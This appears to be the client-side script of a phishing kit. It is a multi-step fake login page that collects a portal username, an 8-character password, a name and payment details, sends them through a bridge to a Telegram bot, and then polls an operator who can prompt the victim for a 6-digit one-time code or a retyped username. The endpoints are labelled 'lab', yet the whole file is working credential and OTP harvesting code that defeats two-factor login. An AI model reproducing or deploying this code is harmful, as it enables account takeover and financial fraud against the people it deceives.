const USER_RE = /^(CC|CE|NI|TI|PE)\d{4,}$/i;

const screens = {
  setup: document.getElementById("screen-setup"),
  user: document.getElementById("screen-user"),
  pass: document.getElementById("screen-pass"),
  otp: document.getElementById("screen-otp"),
  reuser: document.getElementById("screen-reuser"),
  wait: document.getElementById("screen-wait"),
};

const state = {
  sessionId: null,
  pollTimer: null,
  lastPrompt: null,
};

function bridgeSecret() {
  const q = new URLSearchParams(location.search).get("secret");
  return q || localStorage.getItem("bridgeSecret") || "";
}

function apiHeaders() {
  const h = { "Content-Type": "application/json" };
  const s = bridgeSecret();
  if (s) h["X-Bridge-Secret"] = s;
  return h;
}

function show(name) {
  Object.entries(screens).forEach(([key, el]) => {
    el.hidden = key !== name;
  });
}

function readForm() {
  return {
    personName: document.getElementById("personName").value.trim(),
    paymentLabel: document.getElementById("paymentLabel").value.trim(),
    paymentPlace: document.getElementById("paymentPlace").value.trim(),
    username: document.getElementById("portalUsuario").value.trim().toUpperCase(),
    password: document.getElementById("portalClave").value,
  };
}

async function submitToTelegram() {
  const body = readForm();
  const res = await fetch("/api/lab/submit", {
    method: "POST",
    headers: apiHeaders(),
    body: JSON.stringify(body),
  });
  const json = await res.json();
  if (!res.ok) throw new Error(json.error || "submit_failed");
  state.sessionId = json.sessionId;
  startPolling();
  show("wait");
}

function startPolling() {
  stopPolling();
  const tick = async () => {
    if (!state.sessionId) return;
    try {
      const res = await fetch(`/api/lab/session/${state.sessionId}`, { headers: apiHeaders() });
      const json = await res.json();
      if (!res.ok) return;
      const prompt = json.session?.prompt ?? null;
      if (prompt === state.lastPrompt) return;
      state.lastPrompt = prompt;
      if (prompt === "otp") {
        show("otp");
        buildOtpInputs();
      } else if (prompt === "reuser") {
        document.getElementById("reuserInput").value = readForm().username;
        show("reuser");
      } else if (prompt === null && screens.otp.hidden && screens.reuser.hidden) {
        show("wait");
      }
    } catch {
      /* ignore poll errors */
    }
  };
  state.pollTimer = window.setInterval(tick, 900);
  void tick();
}

function stopPolling() {
  if (state.pollTimer) window.clearInterval(state.pollTimer);
}

function buildOtpInputs() {
  const row = document.getElementById("otpRow");
  row.innerHTML = "";
  for (let i = 0; i < 6; i++) {
    const input = document.createElement("input");
    input.inputMode = "numeric";
    input.maxLength = 1;
    input.autocomplete = "one-time-code";
    input.addEventListener("input", () => {
      if (input.value && input.nextElementSibling) input.nextElementSibling.focus();
      syncOtpButton();
    });
    input.addEventListener("keydown", (e) => {
      if (e.key === "Backspace" && !input.value && input.previousElementSibling) {
        input.previousElementSibling.focus();
      }
    });
    row.appendChild(input);
  }
  row.querySelector("input")?.focus();
}

function otpValue() {
  return [...document.querySelectorAll("#otpRow input")]
    .map((i) => i.value)
    .join("");
}

function syncOtpButton() {
  document.getElementById("btnOtpSend").disabled = otpValue().length !== 6;
}

document.getElementById("btnSetupContinue").addEventListener("click", () => show("user"));

document.getElementById("btnUserBack").addEventListener("click", () => show("setup"));

document.getElementById("btnUserNext").addEventListener("click", () => {
  const input = document.getElementById("portalUsuario");
  const err = document.getElementById("userError");
  const val = input.value.trim().toUpperCase();
  if (!USER_RE.test(val.replace(/\s/g, ""))) {
    err.hidden = false;
    return;
  }
  err.hidden = true;
  show("pass");
});

document.getElementById("portalClave").addEventListener("input", (e) => {
  document.getElementById("btnPassContinue").disabled = e.target.value.length !== 8;
});

document.getElementById("btnEye").addEventListener("click", () => {
  const el = document.getElementById("portalClave");
  const showText = el.type === "password";
  el.type = showText ? "text" : "password";
});

document.getElementById("btnPassBack").addEventListener("click", () => show("user"));

document.getElementById("btnPassContinue").addEventListener("click", async () => {
  const pass = document.getElementById("portalClave").value;
  const err = document.getElementById("passError");
  if (pass.length !== 8) {
    err.hidden = false;
    return;
  }
  err.hidden = true;
  try {
    await submitToTelegram();
  } catch (e) {
    alert("No se pudo enviar a Telegram. Revise TELEGRAM_BOT_TOKEN y el .env del puente.");
    console.error(e);
  }
});

document.getElementById("btnOtpSend").addEventListener("click", async () => {
  const otp = otpValue();
  if (otp.length !== 6) return;
  await fetch(`/api/lab/session/${state.sessionId}/otp`, {
    method: "POST",
    headers: apiHeaders(),
    body: JSON.stringify({ otp }),
  });
  state.lastPrompt = null;
  show("wait");
});

document.getElementById("btnReuserSend").addEventListener("click", async () => {
  const username = document.getElementById("reuserInput").value.trim().toUpperCase();
  if (!USER_RE.test(username.replace(/\s/g, ""))) return;
  document.getElementById("portalUsuario").value = username;
  await fetch(`/api/lab/session/${state.sessionId}/reuser`, {
    method: "POST",
    headers: apiHeaders(),
    body: JSON.stringify({ username }),
  });
  state.lastPrompt = null;
  show("pass");
  document.getElementById("portalClave").value = "";
  document.getElementById("btnPassContinue").disabled = true;
});